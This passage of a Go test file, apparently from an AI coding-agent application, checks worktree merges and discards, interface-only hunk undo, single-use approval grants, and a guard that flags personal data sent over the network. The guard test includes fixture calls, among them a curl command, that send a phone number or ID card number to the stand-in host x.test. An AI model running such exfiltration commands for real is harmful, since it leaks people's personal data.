	waitWorktreeIdle(t, tt, a)
	tt.Frame()
	if c.worktree == "" {
		t.Fatalf("worktree was not created: %q", tt.Texts())
	}
	commitFile(t, c.worktree, "merged.txt", "from worktree\n", "wt commit")
	root := a.gitRootOf(c)

	// While another chat holds the project folder's workspace lock the
	// merge is refused and nothing is merged.
	lock, err := workspacelock.Acquire(root)
	if err != nil {
		t.Fatalf("hold the project folder's lock: %v", err)
	}
	err = a.mergeWorktree(c)
	_ = lock.Release()
	if err == nil || !strings.Contains(err.Error(), tr("Another chat is running", "另一个聊天正在运行")) {
		t.Fatalf("merge while the project folder is locked = %v, want the lock refusal", err)
	}
	if _, err := os.Stat(filepath.Join(project, "merged.txt")); !os.IsNotExist(err) {
		t.Fatal("the branch was merged while the project folder was locked")
	}

	// The merge is asked in the interface dialog first; Cancel keeps the
	// project folder as it was.
	a.panel.Set(true)
	a.panelTab.Set(tabDiff)
	setDiffSourceWait(t, tt, a, gitDiffSelection{src: srcWorktreeBase})
	if err := tt.Click(mergeTargetLabel(c)); err != nil {
		t.Fatalf("click the merge action: %v", err)
	}
	tt.Frame()
	if !a.worktreeUI().flowOpen.Peek() || !tt.HasText(tr("Merge the worktree branch?", "合并工作树分支？")) {
		t.Fatalf("the merge was not confirmed in the dialog first: %q", tt.Texts())
	}
	if err := tt.Click(tr("Cancel", "取消")); err != nil {
		t.Fatalf("click Cancel: %v", err)
	}
	tt.Frame()
	if _, err := os.Stat(filepath.Join(project, "merged.txt")); !os.IsNotExist(err) {
		t.Fatal("cancelling the confirmation still merged the branch")
	}

	// Confirming merges with a merge commit and leaves one audit line.
	before := len(audit.Recent(1000))
	if err := tt.Click(mergeTargetLabel(c)); err != nil {
		t.Fatalf("click the merge action: %v", err)
	}
	tt.Frame()
	if err := tt.Click(tr("Merge", "合并")); err != nil {
		t.Fatalf("click Merge: %v", err)
	}
	tt.Frame()
	raw, err := os.ReadFile(filepath.Join(project, "merged.txt"))
	if err != nil || string(raw) != "from worktree\n" {
		t.Fatalf("merged.txt in the project folder = %q (%v)", raw, err)
	}
	if merges := runTestGit(t, project, "log", "--merges", "--oneline"); !strings.Contains(merges, "feat-guard") {
		t.Fatalf("no merge commit: %q", merges)
	}
	entries := audit.Recent(1000)
	if len(entries) != before+1 {
		t.Fatalf("audit grew by %d entries after the merge, want 1: %+v", len(entries)-before, entries)
	}
	last := entries[len(entries)-1]
	if last.Type != audit.TypeFile || last.Tool != "worktree" || last.Action != "merge" ||
		last.Detail != "feat-guard -> "+base {
		t.Fatalf("merge audit entry = %+v, want a worktree merge of feat-guard into %s", last, base)
	}

	// Discard asks first (saying it cannot be undone), holds the same lock
	// and leaves a discard audit line.
	if err := tt.Click(tr("Discard worktree…", "丢弃工作树…")); err != nil {
		t.Fatalf("click the discard action: %v", err)
	}
	tt.Frame()
	if !a.worktreeUI().flowOpen.Peek() || !tt.HasText(tr("Discard the worktree?", "丢弃工作树？")) ||
		!tt.HasText(tr("cannot be undone", "无法恢复")) {
		t.Fatalf("the discard was not confirmed in the dialog first: %q", tt.Texts())
	}
	if err := tt.Click(tr("Cancel", "取消")); err != nil {
		t.Fatalf("click Cancel: %v", err)
	}
	tt.Frame()
	if _, err := os.Stat(c.worktree); err != nil {
		t.Fatalf("cancelling removed the worktree: %v", err)
	}
	lock, err = workspacelock.Acquire(root)
	if err != nil {
		t.Fatalf("hold the project folder's lock: %v", err)
	}
	err = a.discardWorktree(c)
	_ = lock.Release()
	if err == nil || !strings.Contains(err.Error(), tr("Another chat is running", "另一个聊天正在运行")) {
		t.Fatalf("discard while the project folder is locked = %v, want the lock refusal", err)
	}
	if _, err := os.Stat(c.worktree); err != nil {
		t.Fatalf("the worktree was discarded while the project folder was locked: %v", err)
	}
	branch, wtDir := c.worktreeBranch, c.worktree
	a.askDiscardWorktree(c)
	tt.Frame()
	if err := tt.Click(tr("Discard worktree", "丢弃工作树")); err != nil {
		t.Fatalf("click Discard worktree: %v", err)
	}
	tt.Frame()
	if _, err := os.Stat(wtDir); !os.IsNotExist(err) {
		t.Fatalf("the worktree folder remains after discarding: %v", err)
	}
	if out := runTestGit(t, project, "branch", "--list", branch); strings.Contains(out, branch) {
		t.Fatalf("the branch remains after discarding: %q", out)
	}
	found := false
	for _, e := range audit.Recent(1000) {
		if e.Type == audit.TypeFile && e.Tool == "worktree" && e.Action == "discard" && e.Detail == branch {
			found = true
		}
	}
	if !found {
		t.Fatalf("no worktree discard audit entry for %s: %+v", branch, audit.Recent(1000))
	}

	// A conflicting merge is aborted so the project folder is left as it
	// was: clean, no MERGE_HEAD, its own file content.
	project2 := newGitDiffRepo(t)
	base2 := currentBranch(t, project2)
	writeTestFile(t, filepath.Join(project2, "conflict.txt"), "base\n")
	runTestGit(t, project2, "add", "-A")
	runTestGit(t, project2, "commit", "-q", "-m", "base file")
	a2, tt2 := newWorktreeApp(t, project2)
	c2 := a2.cur
	a2.worktreeCommand("/worktree", "feat-conflict "+base2)
	waitWorktreeIdle(t, tt2, a2)
	tt2.Frame()
	if c2.worktree == "" {
		t.Fatalf("worktree was not created: %q", tt2.Texts())
	}
	commitFile(t, c2.worktree, "conflict.txt", "worktree side\n", "wt side")
	commitFile(t, project2, "conflict.txt", "project side\n", "project side")
	if err := a2.mergeWorktree(c2); err == nil || !strings.Contains(err.Error(), tr("put back", "恢复原样")) {
		t.Fatalf("conflicting merge = %v, want the abort message", err)
	}
	if _, err := runGit(project2, "rev-parse", "--verify", "--quiet", "MERGE_HEAD"); err == nil {
		t.Fatal("MERGE_HEAD remains: the conflicting merge was not aborted")
	}
	if got := runTestGit(t, project2, "status", "--porcelain"); got != "" {
		t.Fatalf("the project folder is left dirty after the conflict: %q", got)
	}
	raw, err = os.ReadFile(filepath.Join(project2, "conflict.txt"))
	if err != nil || string(raw) != "project side\n" {
		t.Fatalf("conflict.txt in the project folder = %q (%v), want the project's own text", raw, err)
	}
}

// commitmentHunkUndo: undoing one hunk from the Diff tab is an interface
// action only, never a model tool and never through the approval queue; it
// works only on the chat's own changes, refuses while the chat runs or the
// diff is still being compared, keeps a copy in the file history before
// writing, writes through the sandbox's checked open, audits the undo, and
// puts the viewer back without leaving a copy when the write fails. The
// check drives the real entry point revertDiffHunk on a real chat: the git
// and busy guards, the successful undo with its saved copy and audit line,
// and a failed write.
func commitmentHunkUndo(t *testing.T) {
	for _, name := range toolsurface.Names() {
		for _, bad := range []string{"hunk", "revert", "undo"} {
			if strings.Contains(name, bad) {
				t.Errorf("toolsurface offers the model tool %q: hunk undo stays out of the model's tools", name)
			}
		}
	}
	isolateProfile(t)
	a, tt, note, _, after := hunkDiffApp(t)
	h := tools.NewHistory(tools.DefaultHistoryDir())
	histBefore := len(h.List(""))
	auditBefore := len(audit.Recent(500))

	// A git source is refused with a notice and nothing changes: only the
	// chat's own changes can have a hunk undone.
	setDiffSourceWait(t, tt, a, gitDiffSelection{src: srcUnstaged})
	a.revertDiffHunk(0)
	tt.Frame()
	if data, err := os.ReadFile(note); err != nil || string(data) != after {
		t.Fatalf("note.txt after a revert from a git source = %q, %v; want it unchanged", data, err)
	}
	if !tt.HasText("Undo hunk works only on this chat's own changes.") {
		t.Fatalf("no git-source refusal: %q", tt.Texts())
	}
	setDiffSourceWait(t, tt, a, gitDiffSelection{})
	d := a.diffState
	if d == nil {
		t.Fatal("no diff viewer")
	}
	if hs := d.Hunks(); len(hs) != 2 || hs[0].NewStart >= hs[1].NewStart {
		t.Fatalf("hunks = %+v, want two in file order", hs)
	}

	// A chat that is running its tools is refused with a notice and
	// nothing changes.
	a.cur.busy = true
	a.revertDiffHunk(0)
	tt.Frame()
	a.cur.busy = false
	if data, err := os.ReadFile(note); err != nil || string(data) != after {
		t.Fatalf("note.txt after a revert while busy = %q, %v; want it unchanged", data, err)
	}
	if !tt.HasText("Stop the run first: undoing a hunk changes files between turns.") {
		t.Fatalf("no busy refusal: %q", tt.Texts())
	}
	if got := len(h.List("")); got != histBefore {
		t.Fatalf("file history has %d entries after the refused reverts, want %d", got, histBefore)
	}
	if got := len(audit.Recent(500)); got != auditBefore {
		t.Fatalf("audit has %d entries after the refused reverts, want %d", got, auditBefore)
	}
	// The guard for a diff still being compared off the main thread is
	// exercised by TestDiffHunkRevertRefused.

	// Undoing hunk 0 writes the file, keeps a "diff undo" copy of the file
	// as it was first, audits file/diff/undo and reads the changes again.
	a.revertDiffHunk(0)
	waitDiffReady(t, tt, a)
	tt.Frame()
	want := strings.Replace(after, "changed 03", "line 03", 1)
	if data, err := os.ReadFile(note); err != nil || string(data) != want {
		t.Fatalf("note.txt after undoing hunk 0 = %q, %v; want only the first change undone", data, err)
	}
	if got := d.New.String(); got != want {
		t.Fatalf("the viewer's new text after the revert = %q, want %q", got, want)
	}
	histAfter := h.List("")
	if len(histAfter) != histBefore+1 {
		t.Fatalf("file history has %d entries after the revert, want %d", len(histAfter), histBefore+1)
	}
	e := histAfter[0]
	if e.Note != "diff undo" || e.Undone || e.Session != a.cur.sid || e.Turn != 1 || !e.Existed ||
		filepath.Clean(e.Path) != filepath.Clean(note) {
		t.Fatalf("the saved copy = %+v, want an open diff undo copy of note.txt from turn 1", e)
	}
	bak, err := os.ReadFile(filepath.Join(tools.DefaultHistoryDir(), e.ID, "content.bak"))
	if err != nil || string(bak) != after {
		t.Fatalf("the saved copy's content = %q, %v; want the file before the revert", bak, err)
	}
	entries := audit.Recent(500)
	if len(entries) != auditBefore+1 {
		t.Fatalf("audit has %d entries after the revert, want %d", len(entries), auditBefore+1)
	}
	last := entries[len(entries)-1]
	if last.Type != audit.TypeFile || last.Tool != "diff" || last.Action != "undo" ||
		last.Detail != note || last.Session != a.cur.sid {
		t.Fatalf("audit entry = %+v, want a file/diff/undo of note.txt", last)
	}
	changes := a.diffChanges.Peek()
	if len(changes) != 2 {
		t.Fatalf("changes after the revert = %+v, want the edit and the undo", changes)
	}

	// Select the undo change itself (the file after -> before the revert,
	// one hunk) and make the file read-only: the failed write puts the
	// viewer back, leaves the file as it was and discards the copy just
	// taken for the revert.
	a.diffSel.Set(changes[0].ID)
	a.refreshDiff()
	waitDiffReady(t, tt, a)
	tt.Frame()
	d = a.diffState
	if d == nil {
		t.Fatal("no diff viewer for the undo change")
	}
	if hs := d.Hunks(); len(hs) != 1 {
		t.Fatalf("hunks of the undo change = %+v, want one", hs)
	}
	orig := d.New.String()
	if orig != want {
		t.Fatalf("viewer's new text for the undo change = %q, want %q", orig, want)
	}
	histMid := len(h.List(""))
	auditMid := len(audit.Recent(500))
	if err := os.Chmod(note, 0o444); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = os.Chmod(note, 0o644) })
	a.revertDiffHunk(0)
	tt.Frame()
	if !tt.HasText("Undo hunk failed: the file could not be written:") {
		t.Fatalf("no write failure notice: %q", tt.Texts())
	}
	if got := d.New.String(); got != orig {
		t.Fatalf("viewer's new text after the failed revert = %q, want it put back to %q", got, orig)
	}
	if data, err := os.ReadFile(note); err != nil || string(data) != want {
		t.Fatalf("note.txt after the failed revert = %q, %v; want it unchanged", data, err)
	}
	if got := len(h.List("")); got != histMid {
		t.Fatalf("file history has %d entries after the failed revert, want %d", got, histMid)
	}
	if got := len(audit.Recent(500)); got != auditMid {
		t.Fatalf("audit has %d entries after the failed revert, want %d", got, auditMid)
	}
}

// commitmentApprovalBinding: a dialog answer runs only the exact call it was
// given for (tool and arguments), once, within its short validity window; a
// changed call, a replay or a denied call is refused by the guard.
func commitmentApprovalBinding(t *testing.T) {
	if approval.GrantTTL <= 0 || approval.GrantTTL > 10*time.Minute {
		t.Fatalf("approval.GrantTTL = %v, want a short positive window", approval.GrantTTL)
	}
	approved := approval.Call{CallID: "c1", Name: "write_file", Arguments: `{"path":"a.txt","content":"x"}`}
	var refused []string
	hooks := approval.Guard(approval.GuardConfig{
		OnRuleRefusal: func(_ context.Context, _ approval.Call, reason string) { refused = append(refused, reason) },
	}).Hooks()
	ran := 0
	next := func(context.Context) (any, error) { ran++; return "ran", nil }
	inv := &agent.FunctionInvocationContext{
		Function: functool.MustNew(functool.Config{Name: "write_file", Description: "test"}, func(context.Context, struct{}) (string, error) {
			return "", nil
		}),
		CallID:    "c1",
		Arguments: `{"path":"a.txt","content":"y"}`,
	}
	// Changed arguments: the guard refuses and records the refusal.
	g := approval.NewGrants()
	g.Begin(approved)
	if !g.Approve(approved) {
		t.Fatal("Approve on the surfaced call returned false")
	}
	res, err := hooks.Function(next, approval.WithGrants(context.Background(), g), inv)
	if err != nil {
		t.Fatalf("guard: %v", err)
	}
	if ran != 0 {
		t.Fatal("a call with changed arguments ran on the dialog's approval")
	}
	if text, _ := res.(string); !strings.Contains(text, approval.ErrGrantMismatch.Error()) {
		t.Fatalf("refusal = %q, want the mismatch reason", text)
	}
	if len(refused) != 1 {
		t.Fatalf("refusals = %v, want one audit entry", refused)
	}
	// The exact call runs once; a replay of the same call does not run again.
	g2 := approval.NewGrants()
	g2.Begin(approved)
	if !g2.Approve(approved) {
		t.Fatal("Approve returned false")
	}
	inv.Arguments = approved.Arguments
	ctx := approval.WithGrants(context.Background(), g2)
	if _, err := hooks.Function(next, ctx, inv); err != nil {
		t.Fatalf("guard: %v", err)
	}
	if _, err := hooks.Function(next, ctx, inv); err != nil {
		t.Fatalf("guard: %v", err)
	}
	if ran != 1 {
		t.Fatalf("approved call ran %d times, want 1 (a replay must be refused)", ran)
	}
	// A denied call is refused rather than treated as never needing approval.
	g3 := approval.NewGrants()
	g3.Begin(approved)
	g3.Release(approved)
	if err := g3.Consume(approved); !errors.Is(err, approval.ErrGrantDenied) {
		t.Fatalf("denied call Consume = %v, want ErrGrantDenied", err)
	}
}

// commitmentPIIEgress: a call that would send high-confidence personal data
// (an ID card number, a bank card number, a phone number) to a network target
// asks in every mode but unsafe, can never be remembered or always allowed,
// is high risk, and its label, detail and impact text carry only the category
// and masked fragment; a local write or local command is not an egress, and
// the pii_guard switch is on by default.
func commitmentPIIEgress(t *testing.T) {
	if !defaultConfig().piiGuard() || !(config{}).piiGuard() {
		t.Fatal("the PII guard must be on by default")
	}
	off := false
	if (config{PIIGuard: &off}).piiGuard() {
		t.Fatal("pii_guard false must turn the guard off")
	}
	const phone = "13800138000"
	const idCard = "11010519491231002X"
	ws := sandbox.WorkspaceInfo{Root: t.TempDir(), Mode: sandbox.WorkspaceWrite}
	egress := []struct {
		tool string
		args string
		kind string
	}{
		{"bash", `{"command":"curl -s 'https://x.test/?phone=` + phone + `'"}`, "phone number"},
		{"fetch_url", `{"url":"https://x.test/?id=` + idCard + `"}`, "ID card number"},
		{"web_search", `{"query":"who is ` + phone + `"}`, "phone number"},
	}
	for _, tc := range egress {
		for _, mode := range approval.Modes {
			d := approval.DecideCall(mode, tc.tool, tc.args, ws)
			if mode == approval.Unsafe {
				if d.Verdict != approval.Allow {
					t.Errorf("unsafe %s %s = %v, want allow", tc.tool, tc.args, d.Verdict)
				}
				continue
			}
			if d.Verdict != approval.Ask || !strings.Contains(d.Reason, tc.kind) ||
				strings.Contains(d.Reason, phone) || strings.Contains(d.Reason, idCard) {
				t.Errorf("mode %v %s %s = %v (%s), want ask naming %q with the value masked", mode, tc.tool, tc.args, d.Verdict, d.Reason, tc.kind)
			}
		}
		if approval.RememberKey(tc.tool, tc.args) != "" {
			t.Errorf("%s %s must not be rememberable", tc.tool, tc.args)
		}
		if approval.CanAlwaysAllow(tc.tool, tc.args, ws.Root) {
			t.Errorf("%s %s must not be always allowable", tc.tool, tc.args)
		}
		if approval.RiskFor(tc.tool, tc.args, ws.Root) != approval.RiskHigh {
			t.Errorf("%s %s must be high risk", tc.tool, tc.args)
		}
	}
	if d := approval.DecideCall(approval.Auto, "write_file", `{"path":"a.txt","content":"`+phone+`"}`, ws); d.Verdict != approval.Allow {
		t.Errorf("a local write with a phone number = %v (%s), want allow", d.Verdict, d.Reason)
	}
	if d := approval.DecideCall(approval.Auto, "bash", `{"command":"echo `+phone+`"}`, ws); d.Verdict != approval.Allow {
		t.Errorf("a local command printing a phone number = %v (%s), want allow", d.Verdict, d.Reason)
	}
	c := approval.Call{Name: "bash", Arguments: `{"command":"curl https://x.test/?phone=` + phone + `"}`}
	for _, text := range []string{c.Label(), c.Detail(), c.Impact(ws.Root).Target} {
		if strings.Contains(text, phone) || !strings.Contains(text, "13****00") {
			t.Errorf("call text = %q, want only the masked phone fragment", text)
		}
	}
}
